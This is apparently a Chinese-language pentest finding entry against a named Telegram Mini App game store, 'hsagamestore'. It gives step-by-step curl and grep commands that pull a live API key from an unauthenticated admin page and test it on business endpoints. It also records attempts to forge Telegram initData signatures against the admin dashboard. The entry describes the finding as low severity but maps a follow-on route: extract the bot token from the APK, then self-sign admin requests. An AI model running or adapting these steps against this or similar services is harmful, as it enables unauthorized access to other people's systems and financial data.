# hsagamestore /admin_panel：匿名可读后台页 → 后台准入密钥与鉴权契约泄露

## 结论一句话
robots.txt 主动 Disallow 的 `/admin_panel` 零凭据返回 200 完整后台看板页面，
内联 `<script>` 明文写出后台准入头 `X-API-Key`、`/api/admin/web_dashboard` 的
三头鉴权契约与财务字段结构。该 key 真实有效（可穿第一道门），但第二道门
`X-Telegram-Init-Data` 做真 HMAC 验签 —— 用泄露 key 自签 initData 全部 403。
影响止于信息暴露 + 提供后续利用蓝图，**不等于后台接管**。

## 前置条件
- 无任何凭据：零 Cookie / 零 Authorization / 零会话。
- 目标公网可达；本机若有 HTTP 代理必须 `--noproxy '*'`（代理会改变出口判定、可能 MITM 改写路径）。
- 带浏览器 UA 更稳。

## 步骤 1：robots.txt 先点名后台路径
```bash
curl -sS --noproxy '*' https://<TARGET>/robots.txt
```
```text
User-agent: *
Allow: /
Disallow: /api/
Disallow: /admin_panel
Sitemap: https://<TARGET>/sitemap.xml
```
判据：站点自己声明 `/admin_panel` 是不该被索引的后台入口。

## 步骤 2：零凭据取后台页
```bash
curl -sS --noproxy '*' -o admin_panel.html \
  -w '[%{http_code} len=%{size_download}]\n' https://<TARGET>/admin_panel
```
命中形态：
```text
[200 len=7769]
<title>Admin Dashboard</title>
<script src="https://telegram.org/js/telegram-web-app.js"></script>
```
引用 `telegram-web-app.js` ⇒ 这是 Telegram Mini App 后台形态，身份即 `tg.initData`。

## 步骤 3：从内联脚本提契约（禁止抄死值，key 随构建轮换）
```bash
grep -nE 'X-API-Key|X-User-ID|X-Telegram-Init-Data|web_dashboard' admin_panel.html
grep -oE '[0-9a-f]{64}' admin_panel.html | sort -u
K=$(grep -oE '[0-9a-f]{64}' admin_panel.html | sort -u | head -1)
```
典型内联（第 85–93 行）：
```js
const req = await fetch('/api/admin/web_dashboard', {
  headers: {
    'X-API-Key': '<64 位 hex>',
    'X-User-ID': user_id.toString(),
    'X-Telegram-Init-Data': tg.initData
  }});
```
同一段脚本还列出成功分支渲染字段：`digi_balance`（数字钱包余额）、`today_count`、
`today_cost_rp`（成本）、`today_sales_mmk`（销售额）、`today_profit_mmk`（利润）、
`today_deposit_mmk`（充值额）、`items[].name|qty|subtotal` —— 即后台财务面结构。

取值注意：本页与前端 bundle 两处独立取证，key 的唯一形态就是 **64 位十六进制**。
若抓到中间夹了空格或别的词的串（例如 `....554c` 后跟其他字面量），是转录污染，
用 `grep -oE '[0-9a-f]{64}'` 取纯值。

## 步骤 4：验 key 活性（低权端点，先别打 admin）
```bash
curl -sS --noproxy '*' -H "X-API-Key: $K" \
  -w '\n[%{http_code} len=%{size_download}]\n' \
  https://<TARGET>/api/telegram/gift-stock
```
命中：`200` / 479B / `{"ok":true,"stars":{"total":2100,"items":{"50 stars":100,...}}}`
辅证：`/api/sku_visibility` → `200` / 6924B / `{"success":true,"tickers_on":{...}}`
⇒ key 是真实有效值，不是过期或占位符。

## 步骤 5：打后台第二道门（预期只见 Not Admin）
```bash
curl -sS --noproxy '*' \
  -H "X-API-Key: $K" -H "X-User-ID: <任意 telegram uid>" \
  -w '\n[%{http_code} len=%{size_download}]\n' \
  https://<TARGET>/api/admin/web_dashboard
```
命中：`200` / 39B / `{"success":false,"message":"Not Admin"}`
⇒ key 只过网关第一道门，业务侧仍按 Telegram 身份判定。

## 步骤 6：已证否 —— 泄露 key 不能自签 initData
按 Telegram 官方算法构造：`HMAC_SHA256(key="WebAppData", msg=bot_token)`，
再对 `user=<json>&auth_date=<now>` 求 hash，拼成
`user=%7B%22id%22%3A<uid>%7D&auth_date=<now>&hash=<sig>`：
```bash
curl -sS --noproxy '*' -o /dev/null -w '[%{http_code} len=%{size_download}]\n' \
  -H "X-API-Key: $K" -H "X-User-ID: <uid>" \
  -H 'X-Telegram-Init-Data: user=%7B%22id%22%3A<uid>%7D&auth_date=<now>&hash=<sig>' \
  https://<TARGET>/api/admin/web_dashboard
```
实测（含按官方算法与若干变体共 12 组构造）全部：
`403` / 48B / `{"detail":"Invalid Telegram initData signature"}`
⇒ 服务端真验签，**没有 bot token 就签不出来**。bot token 不在 Web 面（在 APK 内），
本条链路到此为止；后续要走「APK 逆向取 bot token → 再自签」的新前提。

## 判据汇总（三态对照，缺一不可）
| 请求 | 期望 | 说明 |
|---|---|---|
| 无 key 打任意 /api/* | 403 `Access Denied. Invalid Authorization.` | 证明 key 是网关唯一准入判据 |
| 带 key 打 gift-stock / sku_visibility | 200 出数据 | 证明 key 有效 |
| 带 key + 三头打 /api/admin/web_dashboard | `Not Admin` 或 `403 Invalid Telegram initData signature` | 证明后台未被接管 |
| 带 key + 三头出现 `success:true` + `digi_balance` | 才是真越权 | 逐字段核对，别看 HTTP 200 就下结论 |

## 常见失败原因
- `/admin_panel` 404 / 302 / 需登录 ⇒ 页面已下架或加了登录墙，本结论不成立；
  改从前端 bundle 取 key（同目标条目 `hsagamestore-public-apikey-coupon-ticker-unauth`）。
- 页面 200 但 grep 不到 key ⇒ 构建换了页面或 key 移入外部 JS；抓页面引用的全部 .js 再搜
  `X-API-Key` / `[0-9a-f]{64}`。
- 抓到 key 但业务端点 403 ⇒ key 已随构建轮换（旧值不可复用），回步骤 2/3 现取。
- 打 admin 直接 401/403 无 body ⇒ 边缘/WAF 先拦，换 UA、确认 `--noproxy '*'`、必要时钉源站 IP。
- 把 `Not Admin` / `Invalid initData signature` 误判成"后台已接管" ⇒ 最常见误报；
  两者恰恰说明没有接管，不要写进 critical。

## 影响边界（写报告时别夸大）
- 得到：后台入口存在性；后台准入 key（64 位 hex，对部分公开业务端点有效）；后台 API 三头
  契约与财务字段结构；为「APK 取 bot token 后自签 initData」提供完整蓝图。
- 未得到：后台数据（`Not Admin` + initData 验签失败），故定级 low（信息暴露）。
- 关联：同一 key 的更大数据面（券池、成交流水、用户画像、游戏 ID+区服、价格库存全表）
  见条目 `hsagamestore-public-apikey-coupon-ticker-unauth`，本条不重复其内容。